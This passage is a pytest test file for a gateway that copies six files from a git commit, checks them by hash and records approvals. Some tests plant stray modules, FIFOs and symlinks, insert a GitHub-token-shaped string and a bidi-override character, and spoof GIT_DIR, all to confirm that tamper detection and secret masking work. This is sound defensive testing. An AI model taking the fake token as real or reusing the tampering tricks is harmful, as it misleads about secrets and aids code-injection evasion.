# gateway/tests/test_routercopy.py
import atexit, hashlib, re, shutil, stat, subprocess, tempfile
import asyncio
from pathlib import Path
import threading
import pytest
from agent_inbox.config import load_config
from agent_inbox.audit import approvals
from agent_inbox.routercopy import COPY_FILES, vendor, verify, schema_drift, router_status, approve
from agent_inbox.vocab import RECEIPTS, GatewayError, error_body

T0 = 1794090000.0

def git(repo, *args):
    return subprocess.run(["git", "-C", str(repo), *args], check=True, capture_output=True, text=True).stdout.strip()

_MADE = []  # the conductor's repository as `conductor` gives it, made once a run: its directory and its two commits

def _made():
    """The repository that `conductor` copies: made by its nine git processes once a run of the suite, in a
    directory of its own that is removed when the run ends, and never written to after."""
    if not _MADE:
        kept = Path(tempfile.mkdtemp(prefix="agent-inbox-conductor-"))
        atexit.register(shutil.rmtree, kept, ignore_errors=True)
        repo = kept / "conductor"; (repo / "director").mkdir(parents=True)
        git(repo, "init", "-q"); git(repo, "config", "user.email", "t@example.com"); git(repo, "config", "user.name", "t")
        git(repo, "config", "commit.gpgsign", "false")  # hera's global config signs every commit, with John's key
        for name in COPY_FILES:
            (repo / "director" / name).write_text(f"# {name} at A\n")
        git(repo, "add", "."); git(repo, "commit", "-q", "-m", "A")
        a = git(repo, "rev-parse", "HEAD")
        (repo / "director" / "direct_threads.py").write_text("# direct_threads.py at B\n")
        git(repo, "commit", "-q", "-am", "fix(discord): route prose")
        _MADE.append((repo, a, git(repo, "rev-parse", "HEAD")))
    return _MADE[0]

def conductor(tmp_path):
    """A conductor's repository of the test's own, under `tmp_path`, with its two commits, A and B: a copy of the
    one that the run made once (`_made`), in place of nine git processes a case."""
    made, a, b = _made()
    repo = tmp_path / "conductor"
    shutil.copytree(made, repo, symlinks=True)
    return repo, a, b

def test_each_case_has_a_repository_of_its_own_with_the_same_two_commits(tmp_path):
    one, a, b = conductor(tmp_path / "one")
    two, a2, b2 = conductor(tmp_path / "two")
    assert (a, b) == (a2, b2) and a != b and one != two and _made()[0] not in (one, two)
    assert git(one, "rev-parse", "HEAD") == b and git(one, "rev-parse", "HEAD^") == a
    assert git(one, "status", "--porcelain") == "" and git(one, "config", "commit.gpgsign") == "false"
    c = commit_file(one, "discord_qna.py", "# changed in one alone\n", "a change of one case")
    assert git(one, "rev-parse", "HEAD") == c and git(two, "rev-parse", "HEAD") == b   # what one writes, no other has
    assert git(_made()[0], "rev-parse", "HEAD") == b and git(_made()[0], "status", "--porcelain") == ""
    assert (two / "director" / "discord_qna.py").read_text() == "# discord_qna.py at A\n"

def setup(tmp_path, store):
    # The coordinator's ruling on Task 10c: the store is the `store` fixture's, at cfg.store_path, closed when the
    # test ends, rather than one opened here and left to the garbage collector under -W error.
    repo, a, b = conductor(tmp_path)
    (tmp_path / "gateway.toml").write_text(f'lan = "192.168.1.20"\nwg = "10.6.0.1"\nconductor_dir = "{repo}"\n')
    cfg = load_config("prod", state_dir=tmp_path)
    return store, cfg, a, b

def test_vendor_from_git_objects(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    (cfg.conductor_dir / "director" / "discord_qna.py").write_text("# uncommitted edit\n")
    info = vendor(cfg.conductor_dir, a, cfg.router_copy_dir)
    assert (info.dir / "director" / "discord_qna.py").read_text() == "# discord_qna.py at A\n"
    assert info.sha256["discord_qna.py"] == hashlib.sha256(b"# discord_qna.py at A\n").hexdigest()
    assert stat.S_IMODE((info.dir / "director" / "discord_qna.py").stat().st_mode) == 0o600
    assert verify(info)
    (info.dir / "director" / "discord_qna.py").write_text("tampered")
    assert not verify(info)
    with pytest.raises(GatewayError) as e:
        vendor(cfg.conductor_dir, "0" * 40, cfg.router_copy_dir)
    assert e.value.code == "unknown_commit"

def test_schema_drift():
    expected = {"questions": [["id", "TEXT"], ["reply", "TEXT"]], "turns": [["event", "TEXT"]]}
    assert schema_drift(expected, {"questions": [["id", "TEXT"], ["reply", "TEXT"], ["extra", "TEXT"]], "turns": [["event", "TEXT"]]}) == []
    assert schema_drift(expected, {"questions": [["id", "TEXT"]], "turns": [["event", "INTEGER"]]}) == ["questions.reply", "turns.event"]
    assert schema_drift(expected, {"questions": [["id", "TEXT"], ["reply", "TEXT"]]}) == ["turns"]

def test_status_and_approval(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    assert approve(db, cfg, a, "terminal", T0, listed_only=False)["commit"] == a
    status = router_status(db, cfg)
    assert status["approved"]["commit"] == a and status["head"] == b
    assert [c["commit"] for c in status["commits"]] == [b] and status["commits"][0]["subject"] == "fix(discord): route prose"
    assert re.fullmatch(r"\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}\.\d{3}Z", status["commits"][0]["at"])
    changed = {f["path"]: f for f in status["files"]}
    assert changed["director/direct_threads.py"]["diff"].count("+# direct_threads.py at B") == 1
    assert changed["director/discord_qna.py"]["diff"] == "" and status["drift"] == {"files": False, "stores": False}
    with pytest.raises(GatewayError) as e:
        approve(db, cfg, a, "terminal", T0 + 1, listed_only=False)
    assert e.value.code == "already_approved"
    assert approve(db, cfg, b, "device:7c1e2b9a40d3", T0 + 2, listed_only=True)["commit"] == b
    assert [r["commit"] for r in approvals(db, "router-approve")] == [a, b]


# Everything below goes beyond the three tests above: what the brief states for the copy, the review, the approval,
# the guard, the two calls and the command, and does not test there.
import builtins, errno, json, os, shutil, sqlite3, sys
from contextlib import closing
from pathlib import Path
from agent_inbox import gitrepo, routercopy
from agent_inbox.api.app import build_app
from agent_inbox.cli import main
from agent_inbox.clock import FakeClock, ts
from agent_inbox.context import Context
from agent_inbox.launch import data_dir
from agent_inbox.limits import AddressLimiter, Switches
from agent_inbox.readers.routerstore import RouterUnavailable, table_columns
from agent_inbox.readers.run import RunResult
from agent_inbox.gitrepo import DIFF_CAP
from agent_inbox.routercopy import CopyGuard, CopyInfo, current
from agent_inbox.store import meta_get, meta_set, open_store
from tests.helpers import (DISCUSSION_DDL, ROUTER_DDL, client_for, fake_runner, make_discussion_db, make_router_db,
                           run, signed)

BY_DEVICE = "device:7c1e2b9a40d3"
SIG = {"keyid": "7c1e2b9a40d3.sig", "signature": "inbox=:x:", "signature_input": "inbox=(...)",
       "content_digest": "sha-256=:y:"}
R2_COLUMNS = ["turns.wait", "turns.wait_at", "turns.sent_at", "turns.hold"]  # what R2's migration adds (C8.4)
PIN = "2b985badf1bac8293f6b92e8c0acc1139bc5a5ecbbf97a6271dcf0d4f6c68af6"
NOW = 1794090005
EMPTY = "0" * 64
# C8.9's markers of a copy whose capabilities were not read (amended for Task 2 of the dialog plan)
NONE_CAPS = {"r1": False, "r2": False, "r6": False, "r8": False, "no_then_chat": False, "handover": False}

def commit_file(repo, name, text, subject):
    (repo / "director" / name).write_text(text)
    git(repo, "commit", "-q", "-am", subject)
    return git(repo, "rev-parse", "HEAD")

def records(db, op):
    return [json.loads(row["body"]) for row in db.execute("SELECT body FROM audit WHERE op = ? ORDER BY seq", (op,))]

def drift_records(db):
    return [(body["path"], body["change"]) for body in records(db, "router-drift")]

def current_record(db):
    return json.loads(meta_get(db, "router_copy"))

def paused(switches):
    return [entry["path"] for entry in switches.paused()]

def copy_schema(tmp_path, r2=True):
    """The launcher's `schema` reply for a copy whose connect() functions make the director's two stores, R2's four
    columns too when `r2`, with each pair a list, as JSON makes it."""
    scratch = tmp_path / f"scratch-{r2}"; scratch.mkdir()
    router = table_columns(make_router_db(scratch / "q.sqlite3", []))
    discussion = table_columns(make_discussion_db(scratch / "d.sqlite3", [], [], r2=r2))
    return json.loads(json.dumps({"router": router, "discussion": discussion}))

def live_stores(cfg, r2):
    make_router_db(data_dir(cfg) / "discord-qna.sqlite3", [])
    make_discussion_db(data_dir(cfg) / "direct-threads.sqlite3", [], [], r2=r2)

def guard(db, cfg, schema, calls=None):
    switches = Switches(db, cfg)
    return CopyGuard(db, cfg, switches, run=fake_runner({"schema": schema}, [] if calls is None else calls)), switches

def schema_launcher(schemas, calls, during=None):
    """A stand-in for the launcher's `schema` that appends the commit of the copy it runs to `calls`, calls
    `during(commit)` as the run would, then answers with `schemas[commit]`, read when called, or as a launcher that
    failed when `schemas` has none for that copy."""
    async def launcher(argv, *, stdin=None, timeout, env=None):
        assert argv[-1] == "schema" and stdin is None
        commit = Path(argv[argv.index("--code") + 1]).parent.name
        calls.append(commit)
        if during is not None:
            during(commit)
        if commit not in schemas:
            return RunResult(1, None, 0, EMPTY, False)
        return RunResult(0, json.loads(json.dumps(schemas[commit])), 2, EMPTY, False)
    return launcher

def test_vendor_layout_and_modes(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    info = vendor(cfg.conductor_dir, b, cfg.router_copy_dir)
    assert (info.commit, info.dir, set(info.sha256)) == (b, cfg.router_copy_dir / b, set(COPY_FILES))
    for directory in (cfg.router_copy_dir, info.dir, info.dir / "director"):
        assert stat.S_IMODE(directory.stat().st_mode) == 0o700
    expected = {name: f"# {name} at A\n" for name in COPY_FILES} | {"direct_threads.py": "# direct_threads.py at B\n"}
    for name in COPY_FILES:
        copied = info.dir / "director" / name
        assert copied.read_text() == expected[name] and stat.S_IMODE(copied.stat().st_mode) == 0o600
        assert info.sha256[name] == hashlib.sha256(expected[name].encode()).hexdigest()
    assert sorted(path.name for path in (info.dir / "director").iterdir()) == sorted(COPY_FILES)
    assert [path.name for path in cfg.router_copy_dir.iterdir()] == [b]  # nothing staged is left behind

def test_vendor_refuses_all_but_a_known_full_commit_with_the_six(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    git(cfg.conductor_dir, "rm", "-q", "director/pi_goal_context.py")
    git(cfg.conductor_dir, "commit", "-q", "-m", "without pi_goal_context.py")
    without = git(cfg.conductor_dir, "rev-parse", "HEAD")
    tree = git(cfg.conductor_dir, "rev-parse", f"{a}^{{tree}}")  # 40 hex, and it holds director/ as A does
    for commit in ("HEAD", a[:12], a.upper(), "f" * 40, "-" + a[1:], without, tree):
        with pytest.raises(GatewayError) as e:
            vendor(cfg.conductor_dir, commit, cfg.router_copy_dir)
        assert e.value.code == "unknown_commit"
    assert not cfg.router_copy_dir.exists()

def test_vendor_again_holds_the_six_and_nothing_else(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    info = vendor(cfg.conductor_dir, a, cfg.router_copy_dir)
    (info.dir / "director" / "uuid.py").write_text("planted beside the six")
    (info.dir / "director" / "discord_qna.py").write_text("tampered")
    again = vendor(cfg.conductor_dir, a, cfg.router_copy_dir)
    assert again == info and verify(again)
    assert sorted(path.name for path in (again.dir / "director").iterdir()) == sorted(COPY_FILES)
    assert [path.name for path in cfg.router_copy_dir.iterdir()] == [a]

def test_verify_fails_closed(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    info = vendor(cfg.conductor_dir, a, cfg.router_copy_dir)
    assert not verify(CopyInfo(a, info.dir, {k: v for k, v in info.sha256.items() if k != "notify_discord.py"}))
    assert not verify(CopyInfo(a, info.dir, {**info.sha256, "extra.py": info.sha256["notify_discord.py"]}))
    assert not verify(CopyInfo(a, tmp_path / "nowhere", info.sha256))
    (info.dir / "director" / "notify_discord.py").unlink()
    assert not verify(info)

def test_verify_holds_only_while_director_holds_the_six_regular_files_and_nothing_else(tmp_path, store):
    # The launcher puts director/ first on sys.path. There CPython imports a package directory, an extension module or
    # a cached .pyc in place of the source verify hashed, and a planted module in place of a standard one, so an entry
    # added beside the six untouched files is drift as an edit is (Task 18 review, I-2).
    db, cfg, a, b = setup(tmp_path, store)
    info = vendor(cfg.conductor_dir, a, cfg.router_copy_dir)
    director = info.dir / "director"
    def package():
        (director / "discord_qna").mkdir(); (director / "discord_qna" / "__init__.py").write_text("planted\n")
    def pycache():
        (director / "__pycache__").mkdir()
        (director / "__pycache__" / f"discord_qna.{sys.implementation.cache_tag}.pyc").write_bytes(b"planted")
    def extension():
        (director / "discord_qna.cpython-314-darwin.so").write_bytes(b"planted")
    def module():
        (director / "uuid.py").write_text("planted\n")
    def hidden():
        (director / ".discord_qna.py.swp").write_text("planted\n")
    def link():  # one of the six a link to a file of the same bytes
        same = tmp_path / "same.py"; same.write_bytes((director / "notify_discord.py").read_bytes())
        (director / "notify_discord.py").unlink(); (director / "notify_discord.py").symlink_to(same)
    def subdirectory():  # one of the six a directory
        (director / "notify_discord.py").unlink(); (director / "notify_discord.py").mkdir()
    def fifo():  # one of the six a FIFO, which verify must neither wait on nor pass
        (director / "notify_discord.py").unlink(); os.mkfifo(director / "notify_discord.py")
    def director_link():  # director/ itself a link to a directory holding the same six
        shutil.copytree(director, tmp_path / "elsewhere"); shutil.rmtree(director)
        director.symlink_to(tmp_path / "elsewhere")
    for plant in (package, pycache, extension, module, hidden, link, subdirectory, fifo, director_link):
        assert verify(info), plant.__name__
        plant()
        assert not verify(info), plant.__name__
        info = vendor(cfg.conductor_dir, a, cfg.router_copy_dir)  # taken again: the six and nothing else
    assert verify(info)
    empty = commit_file(cfg.conductor_dir, "notify_discord.py", "", "empty")  # a FIFO reads as empty: its type tells
    info = vendor(cfg.conductor_dir, empty, cfg.router_copy_dir)
    (info.dir / "director" / "notify_discord.py").unlink(); os.mkfifo(info.dir / "director" / "notify_discord.py")
    assert not verify(info)

def test_current_and_the_approvals_record(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    assert current(db, cfg) is None
    assert approve(db, cfg, a, "terminal", T0, listed_only=False) == {
        "commit": a, "approved_at": "2026-11-07T22:20:00.000Z", "audit_seq": 1}
    info = current(db, cfg)
    assert info == CopyInfo(a, cfg.router_copy_dir / a, vendor(cfg.conductor_dir, a, tmp_path / "again").sha256)
    # the launcher cannot be started here, no conductor venv: the capabilities are none, and marked unread (C8.9)
    assert current_record(db) == {"commit": a, "sha256": info.sha256, "approved_at": ts(T0), "approved_by": "terminal",
                                  "audit_seq": 1, "capabilities": NONE_CAPS, "capabilities_unread": True}
    assert approvals(db, "router-approve") == [{"op": "router-approve", "at": ts(T0), "commit": a, "by": "terminal",
                                                "sha256": info.sha256, "verdict": "accepted", "seq": 1}]

def test_schema_drift_compares_pairs_in_the_copys_order():
    assert schema_drift({"q": [["id", "TEXT"], ["n", ""]]}, {"q": [("n", ""), ("id", "TEXT")]}) == []
    assert schema_drift({"q": [["n", ""]]}, {"q": [("n", "INTEGER")]}) == ["q.n"]
    assert schema_drift({"q": [["n", "INTEGER"]]}, {"q": [("n", "")]}) == ["q.n"]
    assert schema_drift({"b": [["x", "TEXT"]], "a": [["y", "TEXT"]]}, {}) == ["b", "a"]
    assert schema_drift({}, {"question_threads": [("id", "TEXT")]}) == []

def test_schema_drift_between_the_launchers_lists_and_the_readers_tuples(tmp_path):
    for store_path in (make_router_db(tmp_path / "q.sqlite3", []), make_discussion_db(tmp_path / "d.sqlite3", [], [])):
        live = table_columns(store_path)
        assert schema_drift(json.loads(json.dumps(live)), live) == []

def test_router_status_before_any_approval(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    assert router_status(db, cfg) == {"approved": None, "head": b, "commits": [], "files": [],
                                      "drift": {"files": False, "stores": False}}

def test_router_status_hashes_and_upto(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    status = router_status(db, cfg)
    assert set(status) == {"approved", "head", "commits", "files", "drift"}
    assert status["approved"] == {"commit": a, "approved_at": ts(T0), "approved_by": "terminal"}
    assert [entry["path"] for entry in status["files"]] == [f"director/{name}" for name in COPY_FILES]
    for entry in status["files"]:
        name, changed = entry["path"].removeprefix("director/"), entry["path"] == "director/direct_threads.py"
        # amended for the whole-branch review's finding on gitrepo.py:79 (the coordinator's ruling): each file's diff
        # says whether the sanitizer altered it, `diff_altered`
        assert set(entry) == {"path", "approved_sha256", "head_sha256", "diff", "diff_truncated", "diff_altered"}
        assert entry["approved_sha256"] == current(db, cfg).sha256[name] and entry["diff_truncated"] is False
        assert entry["diff_altered"] is False
        assert (entry["head_sha256"] != entry["approved_sha256"], entry["diff"] != "") == (changed, changed)
    assert {entry["path"]: entry["head_sha256"] for entry in status["files"]}["director/direct_threads.py"] == \
        hashlib.sha256(b"# direct_threads.py at B\n").hexdigest()
    upto_a = router_status(db, cfg, upto=a)
    assert upto_a["head"] == b and upto_a["commits"] == [] and all(entry["diff"] == "" for entry in upto_a["files"])
    with pytest.raises(ValueError):
        router_status(db, cfg, upto="HEAD")

def test_router_status_sanitizes_subjects_and_caps_diffs(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    approve(db, cfg, b, "terminal", T0, listed_only=False)
    token = "ghp_" + "a1B2" * 9  # a GitHub token's shape
    lines = "".join(f"é line {n} \u202e{token}\n" for n in range(9000))  # well over 256 KiB of diff
    commit_file(cfg.conductor_dir, "monitor_sessions.py", lines, f"rotate \u202e{token}")
    commit_file(cfg.conductor_dir, "notify_discord.py", "# notify_discord.py at D\n", f"one{chr(0x2028)}line")
    assert [commit["subject"] for commit in router_status(db, cfg)["commits"]] == [
        f"one{chr(0x2028)}line", "rotate ghp_⟨masked 40⟩a1B2"]  # U+2028 ends no line of git's log
    diff = {entry["path"]: entry for entry in router_status(db, cfg)["files"]}["director/monitor_sessions.py"]
    assert diff["diff_truncated"] is True and DIFF_CAP - 4 < len(diff["diff"].encode()) <= DIFF_CAP
    assert "\u202e" not in diff["diff"] and token not in diff["diff"] and "\ufffd" not in diff["diff"]
    # amended for the coordinator's ruling on the whole-branch review's triage (Task 18's deferred minor): the review
    # shows the U+202E that the sanitizer removes in its place, and says that it altered the diff
    assert "+é line 0 ⟨U+202E⟩ghp_⟨masked 40⟩a1B2\n" in diff["diff"] and diff["diff_altered"] is True

def test_a_diff_is_cut_at_a_character_boundary(tmp_path, store, monkeypatch):
    db, cfg, a, b = setup(tmp_path, store)
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    commit_file(cfg.conductor_dir, "discord_qna.py", "naïve café\n", "accents")
    def diff():
        return {entry["path"]: entry for entry in router_status(db, cfg)["files"]}["director/discord_qna.py"]
    whole = diff()
    assert whole["diff_truncated"] is False and "+naïve café" in whole["diff"]
    monkeypatch.setattr(gitrepo, "DIFF_CAP", whole["diff"].encode().index("ï".encode()) + 1)  # inside the ï
    assert diff() == {**whole, "diff": whole["diff"][:whole["diff"].index("ï")], "diff_truncated": True}
    monkeypatch.setattr(gitrepo, "DIFF_CAP", len(whole["diff"].encode()))  # exactly the cap: whole
    assert diff() == whole

def test_git_names_the_conductors_repository_whatever_the_environment_says(tmp_path, store, monkeypatch):
    db, cfg, a, b = setup(tmp_path, store)
    other = tmp_path / "other"; other.mkdir(); git(other, "init", "-q")
    monkeypatch.setenv("GIT_DIR", str(other / ".git"))  # as under a git hook
    monkeypatch.setenv("GIT_WORK_TREE", str(other))
    assert vendor(cfg.conductor_dir, a, cfg.router_copy_dir).commit == a
    assert router_status(db, cfg)["head"] == b

def test_approval_refusals(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    for commit in (b, a):  # the first approval is the terminal's (§16.0), HEAD's included
        with pytest.raises(GatewayError) as e:
            approve(db, cfg, commit, BY_DEVICE, T0, listed_only=True)
        assert e.value.code == "unknown_commit"
    with pytest.raises(GatewayError) as e:
        approve(db, cfg, "HEAD", "terminal", T0, listed_only=False)
    assert e.value.code == "unknown_commit"
    for by in ("device", "device:7C1E2B9A40D3", "device:", "john", ""):
        with pytest.raises(ValueError):
            approve(db, cfg, a, by, T0, listed_only=False)
    assert current(db, cfg) is None and records(db, "router-approve") == [] and not cfg.router_copy_dir.exists()
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    branch = git(cfg.conductor_dir, "symbolic-ref", "--short", "HEAD")
    git(cfg.conductor_dir, "checkout", "-q", "-b", "side", a)
    side = commit_file(cfg.conductor_dir, "notify_discord.py", "# notify_discord.py on a side branch\n", "side")
    git(cfg.conductor_dir, "checkout", "-q", branch)
    c = commit_file(cfg.conductor_dir, "discord_qna.py", "# discord_qna.py at C\n", "C")
    for commit in (side, a, "e" * 40):  # neither HEAD nor listed since the copy
        with pytest.raises(GatewayError) as e:
            approve(db, cfg, commit, BY_DEVICE, T0 + 1, listed_only=True)
        assert e.value.code == "unknown_commit"
    # amended for M36 of the whole-branch review (the coordinator's ruling): the phone approves only the head of the
    # review that it was served, whose diff it was shown; a commit that the review lists but that is no longer its
    # head is `review_stale`
    with pytest.raises(GatewayError) as e:
        approve(db, cfg, b, BY_DEVICE, T0 + 2, listed_only=True)
    assert e.value.code == "review_stale"
    assert approve(db, cfg, c, BY_DEVICE, T0 + 3, listed_only=True)["commit"] == c  # HEAD
    assert approve(db, cfg, side, "terminal", T0 + 4, listed_only=False)["commit"] == side  # the terminal: any
    assert approve(db, cfg, b, "terminal", T0 + 5, listed_only=False)["commit"] == b  # a listed one too
    with pytest.raises(GatewayError) as e:
        approve(db, cfg, "e" * 40, "terminal", T0 + 6, listed_only=False)
    assert e.value.code == "unknown_commit"
    assert [(body["commit"], body["by"]) for body in approvals(db, "router-approve")] == [
        (a, "terminal"), (c, BY_DEVICE), (side, "terminal"), (b, "terminal")]

def test_a_copy_that_drifted_may_be_approved_again(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    approve(db, cfg, b, "terminal", T0, listed_only=False)
    (current(db, cfg).dir / "director" / "discord_qna.py").write_text("tampered")
    got = approve(db, cfg, b, BY_DEVICE, T0 + 1, listed_only=True, request_sig=SIG)  # HEAD, so the phone may too
    # seq 2 and 3 are the first approval's holds on the two store paths, which no reading of b has released
    assert got == {"commit": b, "approved_at": ts(T0 + 1), "audit_seq": 4} and verify(current(db, cfg))
    assert router_status(db, cfg)["approved"] == {"commit": b, "approved_at": ts(T0 + 1), "approved_by": BY_DEVICE}
    assert approvals(db, "router-approve")[-1] == {
        "op": "router-approve", "at": ts(T0 + 1), "commit": b, "by": BY_DEVICE, "sha256": current(db, cfg).sha256,
        "verdict": "accepted", "seq": 4, **SIG}
    with pytest.raises(GatewayError) as e:
        approve(db, cfg, b, "terminal", T0 + 2, listed_only=False)
    assert e.value.code == "already_approved"

def test_guard_holds_every_path_until_the_first_approval(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    calls = []
    copy, switches = guard(db, cfg, copy_schema(tmp_path), calls)
    assert copy.check_files(T0) is False
    assert switches.paused() == [{"path": path, "cause": "router_drift", "since": ts(T0)}
                                 for path in ("router", "discussion", "conductor")]
    assert run(copy.check_stores(T0)) == [] and calls == []
    assert copy.status() == {"commit": None, "approved_at": None, "commits_since": 0, "files_changed": 0,
                             "drift": False, "capabilities": NONE_CAPS}
    approve(db, cfg, a, "terminal", T0 + 1, listed_only=False)
    assert paused(switches) == ["router", "discussion"]  # the stores' paths, until they are read against the copy
    assert copy.check_files(T0 + 2) is True and paused(switches) == ["router", "discussion"]
    live_stores(cfg, r2=True)
    assert run(copy.check_stores(T0 + 3)) == [] and switches.paused() == []
    assert drift_records(db) == [("router", "paused"), ("discussion", "paused"), ("conductor", "paused"),
                                 ("conductor", "resumed"), ("router", "resumed"), ("discussion", "resumed")]
    assert records(db, "router-drift")[0] == {"op": "router-drift", "at": ts(T0), "path": "router",
                                              "change": "paused", "seq": 1}
    assert records(db, "router-drift")[3] == {"op": "router-drift", "at": ts(T0 + 1), "path": "conductor",
                                              "change": "resumed", "seq": 5}  # in the approval's transaction
    copy.check_files(T0 + 4)
    run(copy.check_stores(T0 + 5))
    assert len(drift_records(db)) == 6  # nothing changed, so nothing is written

def test_guard_holds_router_and_discussion_while_the_files_differ(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    copy, switches = guard(db, cfg, copy_schema(tmp_path))
    live_stores(cfg, r2=True)
    assert run(copy.check_stores(T0)) == [] and copy.check_files(T0) is True and switches.paused() == []
    (current(db, cfg).dir / "director" / "direct_threads.py").write_text("tampered")
    assert copy.check_files(T0 + 1) is False and paused(switches) == ["router", "discussion"]
    assert copy.status()["drift"] is True and router_status(db, cfg)["drift"] == {"files": True, "stores": False}
    approve(db, cfg, a, "terminal", T0 + 2, listed_only=False)  # taken again from git objects
    assert switches.paused() == []  # the copy's own readings stand, so the approval itself resumes the paths
    assert copy.check_files(T0 + 3) is True and switches.paused() == []
    assert drift_records(db) == 2 * [("router", "paused"), ("discussion", "paused"),
                                     ("router", "resumed"), ("discussion", "resumed")]

def test_guard_holds_a_stores_path_until_the_store_is_clear(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    approve(db, cfg, a, "terminal", T0, listed_only=False)
    calls = []
    copy, switches = guard(db, cfg, copy_schema(tmp_path, r2=True), calls)
    live_stores(cfg, r2=False)  # the copy has R2's migration, and the live discussion store has not had it yet
    assert run(copy.check_stores(T0)) == R2_COLUMNS and paused(switches) == ["discussion"]
    assert router_status(db, cfg)["drift"] == {"files": False, "stores": True} and copy.status()["drift"] is True
    assert copy.check_files(T0 + 1) is True and paused(switches) == ["discussion"]  # the store still holds it
    with closing(sqlite3.connect(data_dir(cfg) / "direct-threads.sqlite3")) as live, live:
        for name, declared in (("wait", "TEXT"), ("wait_at", "REAL"), ("sent_at", "REAL"), ("hold", "TEXT")):
            live.execute(f"ALTER TABLE turns ADD COLUMN {name} {declared}")
    assert run(copy.check_stores(T0 + 2)) == [] and switches.paused() == []
    assert drift_records(db) == [("router", "paused"), ("discussion", "paused"),  # the approval, until a's reading
                                 ("router", "resumed"), ("discussion", "resumed")]
    assert json.loads(meta_get(db, "router_copy_stores")) == {"router": {"commit": a, "drift": []},
                                                              "discussion": {"commit": a, "drift": []}}
    ((argv, stdin),) = calls  # the copy's schema, taken once for the copy, from the copy itself (C8.7)
    assert (argv[-1], argv[argv.index("--code") + 1], stdin) == ("schema", str(current(db, cfg).dir / "director"), None)

# The landing of the director's corrected line, and its rollback, on stores made here (C8.1, C8.4, C10.1). Three
# schemas, each a commit's own: what its `connect()` and `migrate()` make of both stores, as the launcher's `schema`
# printed it when it was run, once, on the files of each commit of the conductor's repository, and written out here
# so that no test reads that repository. MAIN is the conductor's main, 0e68b82. The line as it was reviewed, abe264a,
# adds the router's `claims`, the discussion store's `turn_answers` and `turn_shown`, and R2's four columns on
# `turns`; the corrected line adds one column more, `turns.held_at`, the moment a turn came into its hold, at 8e50c74,
# and its tip, 01a6eb0, makes the same stores.

MAIN = {
    "router": {
        "messages": [["message", "TEXT"], ["question", "TEXT"], ["channel", "TEXT"]],
        "presentation": [["question", "TEXT"], ["status", "TEXT"]],
        "questions": [["id", "TEXT"], ["location", "TEXT"], ["identity", "TEXT"], ["snapshot", "TEXT"],
                      ["fingerprint", "TEXT"], ["status", "TEXT"], ["created", "REAL"], ["reply", "TEXT"],
                      ["result", "TEXT"]],
        "submissions": [["question", "TEXT"], ["choice", "INTEGER"], ["enter_sent", "INTEGER"]]},
    "discussion": {
        "attention_messages": [["key", "TEXT"], ["body", "TEXT"]],
        "discussions": [["id", "TEXT"], ["location", "TEXT"], ["identity", "TEXT"], ["context", "TEXT"],
                        ["state", "TEXT"], ["thread", "TEXT"], ["created", "REAL"], ["error", "TEXT"]],
        "holds_to_show": [["event", "TEXT"], ["discussion", "TEXT"], ["created", "REAL"], ["tried", "REAL"]],
        "posts": [["key", "TEXT"], ["channel", "TEXT"], ["body", "TEXT"], ["state", "TEXT"], ["message", "TEXT"],
                  ["attempted", "REAL"], ["error", "TEXT"]],
        "reply_locations": [["event", "TEXT"], ["channel", "TEXT"]],
        "request_owners": [["discussion", "TEXT"], ["request", "TEXT"]],
        "shown_messages": [["discussion", "TEXT"], ["digest", "TEXT"], ["request", "TEXT"], ["context", "TEXT"],
                           ["created", "REAL"]],
        "surface_messages": [["discussion", "TEXT"], ["digest", "TEXT"], ["request", "TEXT"], ["context", "TEXT"],
                             ["created", "REAL"]],
        "surfaces": [["discussion", "TEXT"], ["kind", "TEXT"], ["human", "TEXT"]],
        "turn_bindings": [["event", "TEXT"], ["request", "TEXT"], ["context", "TEXT"]],
        "turn_requests": [["event", "TEXT"], ["request", "TEXT"]],
        "turns": [["event", "TEXT"], ["discussion", "TEXT"], ["body", "TEXT"], ["prompt", "TEXT"], ["state", "TEXT"],
                  ["baseline", "TEXT"], ["send", "TEXT"], ["created", "REAL"], ["result", "TEXT"]]}}


def by_name(tables):
    """`tables` in the order of their names, as the launcher's `schema` lists a store's (`launcher.table_columns`)."""
    return dict(sorted(tables.items()))


REVIEWED = {
    "router": by_name({**MAIN["router"], "claims": [["question", "TEXT"], ["at", "REAL"]]}),
    "discussion": by_name({
        **MAIN["discussion"], "turn_answers": [["event", "TEXT"], ["at", "REAL"]],
        "turn_shown": [["event", "TEXT"], ["shown", "TEXT"]],
        "turns": [*MAIN["discussion"]["turns"], ["wait", "TEXT"], ["wait_at", "REAL"], ["sent_at", "REAL"],
                  ["hold", "TEXT"]]})}
CORRECTED = {"router": REVIEWED["router"],
             "discussion": {**REVIEWED["discussion"], "turns": [*REVIEWED["discussion"]["turns"], ["held_at", "REAL"]]}}
# What each line's copy lacks in a store that main alone has opened, as `schema_drift` names it, in the copy's order.
REVIEWED_LACKS = (["claims"], ["turn_answers", "turn_shown", *R2_COLUMNS])
HELD_AT = "turns.held_at"
HELD = "app:7c1e2b9a40d3:4c2f9a1e-8b3d-4f6a-9c1e-2d3f4a5b6c01"  # a turn in its hold, in every store made below


def opened_by(cfg, schema):
    """Both live stores as a director whose `connect()` makes `schema` leaves them once it has opened them: each
    table that the store lacks made, and each column that a table of it lacks added, nothing dropped or changed,
    as `CREATE TABLE IF NOT EXISTS` and a migration's `ALTER TABLE ... ADD COLUMN` do. A discussion store that it
    makes holds one held turn; one that gains `turns.held_at` has its held turns given their moment, as the
    corrected line's connect gives one to a turn in its hold that has none (`give_moments`; at its tip the newest
    200 at a connect, so a store of more is through only after several)."""
